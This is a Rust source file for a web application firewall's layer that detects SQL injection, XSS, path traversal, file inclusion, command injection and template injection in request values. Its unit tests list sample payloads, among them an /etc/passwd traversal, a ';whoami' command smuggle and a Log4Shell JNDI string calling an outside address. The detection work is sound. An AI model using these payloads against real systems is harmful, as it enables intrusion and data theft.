//! The semantic layer: is a value a working fragment of some language?
//!
//! Rules ask whether a value looks like an attack. This layer asks whether
//! it would do something if it reached an interpreter: parse as SQL that
//! changes a query, as markup that runs script, as a path that leaves its
//! directory, as a shell command line. Each value is looked at as sent and
//! after every further round of decoding a backend might apply.
//!
//! Findings are signals like any other; whether one blocks is the decision
//! layer's business.

mod decode;

/// Bytes of request values analyzed per request. The analyzers are linear,
/// so this bounds the work: content made to be slow took about 140 µs per KB
/// in one measurement, so about 70 ms for the budget. Values are analyzed whole, so padding one does not hide what follows
/// it; what does not fit is not analyzed and is reported. Most requests fit,
/// but not all: a JSON body repeats each key in the name of every value below
/// it, so a crafted one under the default body limit can go past this.
pub(crate) const BUDGET: usize = 512 << 10;
mod path;
mod shell;
mod template;

/// What a finding says the value is.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Kind {
    Sqli,
    Xss,
    PathTraversal,
    FileInclusion,
    CommandInjection,
    TemplateInjection,
    /// Findings about the request's framing rather than a value: method,
    /// protocol, headers. From built-in checks, not an analyzer of values.
    Protocol,
    /// A client naming itself as a scanner.
    Scanner,
    SessionFixation,
}

impl Kind {
    /// The kinds the analyzers of values report: what exclusions name and
    /// what the semantic layer's budget is spent on.
    pub(crate) const ALL: [Kind; 6] = [
        Self::Sqli,
        Self::Xss,
        Self::PathTraversal,
        Self::FileInclusion,
        Self::CommandInjection,
        Self::TemplateInjection,
    ];

    /// Tags of rules that look for the same attack (the core rule set's
    /// names), for agreement under `combine`. Which rules release a finding
    /// when removed goes by rule id instead ([`released_by`]).
    pub(crate) fn rule_tags(self) -> &'static [&'static str] {
        match self {
            Self::Sqli => &["attack-sqli"],
            Self::Xss => &["attack-xss"],
            Self::PathTraversal => &["attack-lfi"],
            Self::FileInclusion => &["attack-lfi", "attack-rfi"],
            Self::CommandInjection => &["attack-rce"],
            Self::TemplateInjection => &["attack-ssti", "attack-injection-java"],
            Self::Protocol | Self::Scanner | Self::SessionFixation => &[],
        }
    }

    /// The kind reads values, so the semantic layer's budget bounds what it
    /// saw: only then does running out of budget leave it undecided.
    pub(crate) fn reads_values(self) -> bool {
        Self::ALL.contains(&self)
    }

    /// Something reports findings of this kind. The three kinds from
    /// built-in checks have none yet; their category cannot be switched
    /// until they do.
    pub(crate) fn produced(self) -> bool {
        Self::ALL.contains(&self)
    }

    /// Tags of rules whose match agrees with a finding of this kind. Wider
    /// than [`Kind::rule_tags`]: the rule set looks for stream wrappers among
    /// its PHP rules (933140, 933200) and files Log4Shell (944150) under
    /// remote code execution. Wider only here, so that excluding one of its
    /// many PHP or command rules does not release these findings.
    pub(crate) fn agreeing_tags(self) -> &'static [&'static str] {
        match self {
            Self::FileInclusion => &["attack-lfi", "attack-rfi", "attack-injection-php"],
            Self::TemplateInjection => &["attack-ssti", "attack-injection-java", "attack-rce"],
            other => other.rule_tags(),
        }
    }

    /// What [`Kind::name`] gives, for every kind in [`Kind::ALL`]: the ones
    /// exclusions may name.
    pub const ALL_NAMES: [&'static str; 6] = [
        "sqli",
        "xss",
        "path-traversal",
        "file-inclusion",
        "command-injection",
        "template-injection",
    ];

    /// The kind [`Kind::name`] gives `name`.
    #[must_use]
    pub fn from_name(name: &str) -> Option<Self> {
        Self::ALL.into_iter().find(|kind| kind.name() == name)
    }

    pub fn name(self) -> &'static str {
        match self {
            Self::Sqli => "sqli",
            Self::Xss => "xss",
            Self::PathTraversal => "path-traversal",
            Self::FileInclusion => "file-inclusion",
            Self::CommandInjection => "command-injection",
            Self::TemplateInjection => "template-injection",
            Self::Protocol => "protocol",
            Self::Scanner => "scanner",
            Self::SessionFixation => "session-fixation",
        }
    }
}

/// How sure an analyzer is that the value works as an attack.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Confidence {
    /// Plausible, and also plausible as ordinary input.
    Medium,
    /// The value parses as the attack it looks like.
    High,
}

/// The kinds of finding that stop blocking when the rule with this id is
/// removed or excluded: those of the category its id belongs to
/// (`category.rs`) that something reports, and no other. By id, not by
/// tag: tags are shared across categories (`attack-rce` is on command,
/// Node.js, Java and response rules alike), and excluding a Java rule must
/// not stop command injection from being blocked. Published in the rule inventory, so that whoever writes
/// policies reads the same answer the engine acts on.
#[must_use]
pub fn released_by(rule_id: u64) -> Vec<Kind> {
    // Only kinds something reports: releasing one nothing reports would only
    // read as a relaxation where there is none.
    crate::category::Category::of(rule_id)
        .map(|category| {
            category
                .kinds()
                .iter()
                .copied()
                .filter(|kind| kind.produced())
                .collect()
        })
        .unwrap_or_default()
}

/// The kinds of finding a match of a rule with these tags agrees with.
#[must_use]
pub fn agreeing_with(tags: &[String]) -> Vec<Kind> {
    kinds_tagged(tags, Kind::agreeing_tags)
}

fn kinds_tagged(tags: &[String], of: fn(Kind) -> &'static [&'static str]) -> Vec<Kind> {
    Kind::ALL
        .into_iter()
        .filter(|kind| tags.iter().any(|tag| of(*kind).contains(&tag.as_str())))
        .collect()
}

/// The collection and member a location names, written the way both the
/// rules (`ARGS:q`) and this layer (`ARGS_GET:q`) can be compared in: query
/// and body arguments are both arguments, the path without its query string
/// is the path, and an XML document is one value. `REQUEST_URI` and the like
/// also hold the query string, so they are not the path.
pub(crate) fn value_of(location: &str) -> (&str, &str) {
    let (collection, member) = location.split_once(':').unwrap_or((location, ""));
    match collection {
        "ARGS" | "ARGS_GET" | "ARGS_POST" => ("ARGS", member),
        "ARGS_NAMES" | "ARGS_GET_NAMES" | "ARGS_POST_NAMES" => ("ARGS_NAMES", member),
        "REQUEST_FILENAME" | "REQUEST_BASENAME" => ("PATH", ""),
        "XML" => ("XML", ""),
        other => (other, member),
    }
}

/// Which analyzers a value is offered to.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Offer {
    /// Everything: arguments, cookies, document text.
    All,
    /// Only the path analyzers: file names, the request path.
    PathOnly,
    /// Only what looks for code by what opens it, and can tell text from code
    /// over a long stretch: shell and template expressions.
    CodeOnly,
}

/// One value from the request, and where it came from.
pub(crate) struct Input {
    pub(crate) location: String,
    pub(crate) value: Vec<u8>,
    pub(crate) offer: Offer,
    /// Kinds whose rules were removed for this request or excluded by the
    /// policy: findings of these kinds do not block.
    pub(crate) removed: Vec<Kind>,
    /// Kinds whose rules were told to leave this value alone.
    pub(crate) left_alone: Vec<Kind>,
    /// Kinds the policy leaves this value out of, for the semantic layer.
    pub(crate) excluded: Vec<Kind>,
}

/// Why a finding does not block.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Held {
    /// The rules for its kind were removed or excluded.
    Removed,
    /// The value was removed from the rules for its kind.
    LeftAlone,
    /// The policy leaves the value out of the semantic layer for its kind.
    Excluded,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct Finding {
    pub(crate) kind: Kind,
    pub(crate) confidence: Confidence,
    pub(crate) location: String,
    /// The reading the analyzer matched, shortened.
    pub(crate) evidence: Vec<u8>,
    /// What the analyzer recognised: a fingerprint, a command, a target.
    pub(crate) detail: String,
    /// Rounds of decoding before the value read as an attack.
    pub(crate) decoded: usize,
    /// Why it must not block, if it must not.
    pub(crate) held: Option<Held>,
}

/// What the layer found in one request.
#[derive(Debug, Default)]
pub(crate) struct Report {
    /// All of them, the most certain first. The caller lists at most
    /// [`MAX_FINDINGS`], after deciding which matter most.
    pub(crate) findings: Vec<Finding>,
    /// Values not analyzed, or not to the end, because the [`BUDGET`] was
    /// spent: the first one's location, and how many.
    pub(crate) truncated: Option<(String, usize)>,
    /// Values that still changed after the last round of decoding: the
    /// first one's location, and how many.
    pub(crate) undecoded: Option<(String, usize)>,
}

fn count(slot: &mut Option<(String, usize)>, location: &str) {
    match slot {
        Some((_, count)) => *count += 1,
        None => *slot = Some((location.to_string(), 1)),
    }
}

/// Findings reported for one request; each is a signal, and a request with
/// thousands of arguments must not make thousands of them.
pub(crate) const MAX_FINDINGS: usize = 32;
const MAX_EVIDENCE: usize = 128;

fn finding(
    kind: Kind,
    confidence: Confidence,
    input: &Input,
    reading: &[u8],
    detail: String,
    decoded: usize,
) -> Finding {
    Finding {
        kind,
        confidence,
        location: input.location.clone(),
        evidence: reading[..reading.len().min(MAX_EVIDENCE)].to_vec(),
        detail,
        decoded,
        held: if input.removed.contains(&kind) {
            Some(Held::Removed)
        } else if input.left_alone.contains(&kind) {
            Some(Held::LeftAlone)
        } else if input.excluded.contains(&kind) {
            Some(Held::Excluded)
        } else {
            None
        },
    }
}

/// What the analyzers recognise in `input`, at most one finding per kind:
/// the most certain one, from the fewest rounds of decoding.
/// Returns whether decoding came to an end.
fn analyze_one(input: &Input, value: &[u8], out: &mut Vec<Finding>) -> bool {
    let mut found: Vec<Finding> = Vec::new();
    let mut keep = |candidate: Finding| match found.iter_mut().find(|f| f.kind == candidate.kind) {
        Some(existing) if existing.confidence >= candidate.confidence => {}
        Some(existing) => *existing = candidate,
        None => found.push(candidate),
    };
    let (readings, done) = decode::readings(value);
    for (decoded, reading) in readings.iter().enumerate() {
        let path = (input.offer != Offer::CodeOnly)
            .then(|| path::analyze(reading))
            .flatten();
        if let Some(path) = path {
            let (kind, detail) = match &path {
                path::PathFinding::Wrapper { scheme } => (Kind::FileInclusion, scheme.to_string()),
                path::PathFinding::Traversal { climbs, target } => (
                    Kind::PathTraversal,
                    match target {
                        Some(target) => format!("climbs {climbs} to {target}"),
                        None => format!("climbs {climbs}"),
                    },
                ),
                path::PathFinding::Sensitive { target, .. } => {
                    (Kind::PathTraversal, target.clone())
                }
                path::PathFinding::DataUrl => (Kind::FileInclusion, "data:".to_string()),
            };
            let confidence = if path.certain() {
                Confidence::High
            } else {
                Confidence::Medium
            };
            keep(finding(kind, confidence, input, reading, detail, decoded));
        }
        if input.offer == Offer::PathOnly {
            continue;
        }
        let fingerprint = (input.offer != Offer::CodeOnly)
            .then(|| crate::sqli::detect_shared(reading))
            .flatten();
        if let Some(fingerprint) = fingerprint {
            let detail = String::from_utf8_lossy(fingerprint.as_bytes()).into_owned();
            keep(finding(
                Kind::Sqli,
                Confidence::High,
                input,
                reading,
                detail,
                decoded,
            ));
        }
        if input.offer != Offer::CodeOnly && crate::operator::detect_xss(reading) {
            keep(finding(
                Kind::Xss,
                Confidence::High,
                input,
                reading,
                String::new(),
                decoded,
            ));
        }
        if let Some(expression) = template::analyze(reading) {
            let confidence = if expression.runtime {
                Confidence::High
            } else {
                Confidence::Medium
            };
            keep(finding(
                Kind::TemplateInjection,
                confidence,
                input,
                reading,
                expression.what,
                decoded,
            ));
        }
        if let Some(command) = shell::analyze(reading) {
            let confidence = if command.certain {
                Confidence::High
            } else {
                Confidence::Medium
            };
            keep(finding(
                Kind::CommandInjection,
                confidence,
                input,
                reading,
                command.command,
                decoded,
            ));
        }
    }
    out.extend(found);
    done
}

/// What the analyzers find in all of a request's inputs, on a fresh budget.
/// Production draws from the request's shared budget via [`analyze_within`];
/// this whole-budget form is kept for tests.
#[cfg(test)]
pub(crate) fn analyze(inputs: &[Input]) -> Report {
    analyze_within(inputs, &mut BUDGET.clone())
}

/// [`analyze`] on what is left of a budget, which it takes from.
pub(crate) fn analyze_within(inputs: &[Input], budget: &mut usize) -> Report {
    let mut report = Report::default();
    let mut all = Vec::new();
    for input in inputs {
        // The part that fits; the rest of this value and every value after
        // it are counted, not analyzed.
        let fits = input.value.len().min(*budget);
        *budget -= fits;
        if fits < input.value.len() {
            count(&mut report.truncated, &input.location);
        }
        if fits == 0 {
            continue;
        }
        if !analyze_one(input, &input.value[..fits], &mut all) {
            count(&mut report.undecoded, &input.location);
        }
    }
    // Stable: equally certain findings keep the order of the request. A
    // finding that may block comes before one that may not.
    all.sort_by_key(|f| (std::cmp::Reverse(f.confidence), f.held.is_some()));
    report.findings = all;
    report
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn every_kind_is_named_both_ways() {
        for (kind, name) in Kind::ALL.into_iter().zip(Kind::ALL_NAMES) {
            assert_eq!(kind.name(), name);
            assert_eq!(Kind::from_name(name), Some(kind));
        }
        assert_eq!(Kind::from_name("SQLI"), None);
    }

    fn kinds(value: &str) -> Vec<(Kind, Confidence)> {
        let input = Input {
            location: "ARGS:q".to_string(),
            value: value.as_bytes().to_vec(),
            offer: Offer::All,
            removed: Vec::new(),
            left_alone: Vec::new(),
            excluded: Vec::new(),
        };
        analyze(&[input])
            .findings
            .into_iter()
            .map(|f| (f.kind, f.confidence))
            .collect()
    }

    #[test]
    fn each_language_is_recognised() {
        assert_eq!(kinds("1' OR '1'='1"), [(Kind::Sqli, Confidence::High)]);
        assert_eq!(
            kinds("<img src=x onerror=alert(1)>"),
            [(Kind::Xss, Confidence::High)]
        );
        assert_eq!(
            kinds("../../../../etc/passwd"),
            [(Kind::PathTraversal, Confidence::High)]
        );
        assert_eq!(
            kinds("php://filter/resource=index.php"),
            [(Kind::FileInclusion, Confidence::High)]
        );
        assert_eq!(
            kinds("127.0.0.1;whoami"),
            [(Kind::CommandInjection, Confidence::High)]
        );
        assert_eq!(
            kinds("${jndi:ldap://203.0.113.5/a}"),
            [(Kind::TemplateInjection, Confidence::High)]
        );
    }

    #[test]
    fn encoding_does_not_hide_a_payload() {
        let found = analyze(&[Input {
            location: "ARGS:file".to_string(),
            value: b"%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd".to_vec(),
            offer: Offer::All,
            removed: Vec::new(),
            left_alone: Vec::new(),
            excluded: Vec::new(),
        }])
        .findings;
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].kind, Kind::PathTraversal);
        assert_eq!(found[0].decoded, 2);
        assert_eq!(kinds("%3Cscript%3Ealert(1)%3C/script%3E")[0].0, Kind::Xss);
    }

    #[test]
    fn a_file_name_is_only_a_path() {
        let found = analyze(&[Input {
            location: "FILES:upload".to_string(),
            value: b"1' or '1'='1 ; whoami ../../../etc/passwd".to_vec(),
            offer: Offer::PathOnly,
            removed: Vec::new(),
            left_alone: Vec::new(),
            excluded: Vec::new(),
        }])
        .findings;
        assert!(found.iter().all(|f| f.kind == Kind::PathTraversal));
    }

    #[test]
    fn ordinary_input_raises_nothing() {
        for value in [
            "hello world",
            "john.smith@example.com",
            "The quick brown fox; it jumps & runs",
            "2024-10-14",
            "a/b/c.png",
            "100% sure",
            "Tom's diner",
            "{\"a\": 1}",
        ] {
            assert_eq!(kinds(value), [], "{value}");
        }
    }

    #[test]
    fn locations_compare_as_the_value_they_name() {
        let same = |a: &str, b: &str| value_of(a) == value_of(b);
        assert!(same("ARGS:q", "ARGS_GET:q"));
        assert!(same("ARGS_POST:q", "ARGS_POST:q"));
        assert!(same("ARGS_NAMES:q", "ARGS_POST_NAMES:q"));
        assert!(same("REQUEST_BASENAME", "REQUEST_FILENAME"));
        assert!(same("XML://@a", "XML:/*"));
        assert!(same("REQUEST_COOKIES:s", "REQUEST_COOKIES:s"));
        assert!(!same("ARGS:q", "ARGS_GET:r"));
        assert!(!same("ARGS:q", "ARGS_NAMES:q"));
        assert!(!same("REQUEST_COOKIES:q", "ARGS_GET:q"));
        // These hold the query string as well.
        assert!(!same("REQUEST_URI", "REQUEST_FILENAME"));
    }

    #[test]
    fn every_finding_is_returned_for_the_caller_to_choose_from() {
        let inputs: Vec<Input> = (0..100)
            .map(|i| Input {
                location: format!("ARGS:a{i}"),
                value: b"1' OR '1'='1".to_vec(),
                offer: Offer::All,
                removed: Vec::new(),
                left_alone: Vec::new(),
                excluded: Vec::new(),
            })
            .collect();
        assert_eq!(analyze(&inputs).findings.len(), 100);
    }

    #[test]
    fn values_are_analyzed_whole_until_the_budget_is_spent() {
        let input = |location: &str, value: Vec<u8>| Input {
            location: location.to_string(),
            value,
            offer: Offer::All,
            removed: Vec::new(),
            left_alone: Vec::new(),
            excluded: Vec::new(),
        };
        let padded = |length: usize| {
            let mut value = vec![b' '; length];
            value.extend_from_slice(b"1' OR '1'='1");
            value
        };
        // Padding within the budget hides nothing.
        let report = analyze(&[input("ARGS:q", padded(64 << 10))]);
        assert_eq!(report.truncated, None);
        assert_eq!(report.findings[0].kind, Kind::Sqli);
        // Past the budget: the beginning only, and said so.
        let report = analyze(&[
            input("ARGS:big", vec![b'a'; BUDGET - 1]),
            input("ARGS:short", b"x".to_vec()),
            input("ARGS:q", padded(16)),
            input("ARGS:r", b"y".to_vec()),
        ]);
        assert_eq!(report.truncated, Some(("ARGS:q".to_string(), 2)));
        assert!(report.findings.is_empty());
        // Exactly the budget: all analyzed.
        let report = analyze(&[input("ARGS:a", vec![b'a'; BUDGET])]);
        assert_eq!(report.truncated, None);
    }

    #[test]
    fn a_value_still_encoded_after_the_last_round_is_reported() {
        let input = Input {
            location: "ARGS:q".to_string(),
            value: b"%2525252527".to_vec(),
            offer: Offer::All,
            removed: Vec::new(),
            left_alone: Vec::new(),
            excluded: Vec::new(),
        };
        assert_eq!(analyze(&[input]).undecoded, Some(("ARGS:q".to_string(), 1)));
    }

    #[test]
    fn a_held_kind_is_marked_and_listed_after_the_others() {
        let report = analyze(&[
            Input {
                location: "ARGS:a".to_string(),
                value: b"1' OR '1'='1".to_vec(),
                offer: Offer::All,
                removed: Vec::new(),
                left_alone: vec![Kind::Sqli],
                excluded: Vec::new(),
            },
            Input {
                location: "ARGS:b".to_string(),
                value: b"1' OR '1'='1".to_vec(),
                offer: Offer::All,
                removed: vec![Kind::Xss],
                left_alone: Vec::new(),
                excluded: Vec::new(),
            },
        ]);
        let found: Vec<(&str, Option<Held>)> = report
            .findings
            .iter()
            .map(|f| (f.location.as_str(), f.held))
            .collect();
        assert_eq!(found, [("ARGS:b", None), ("ARGS:a", Some(Held::LeftAlone))]);
    }
}
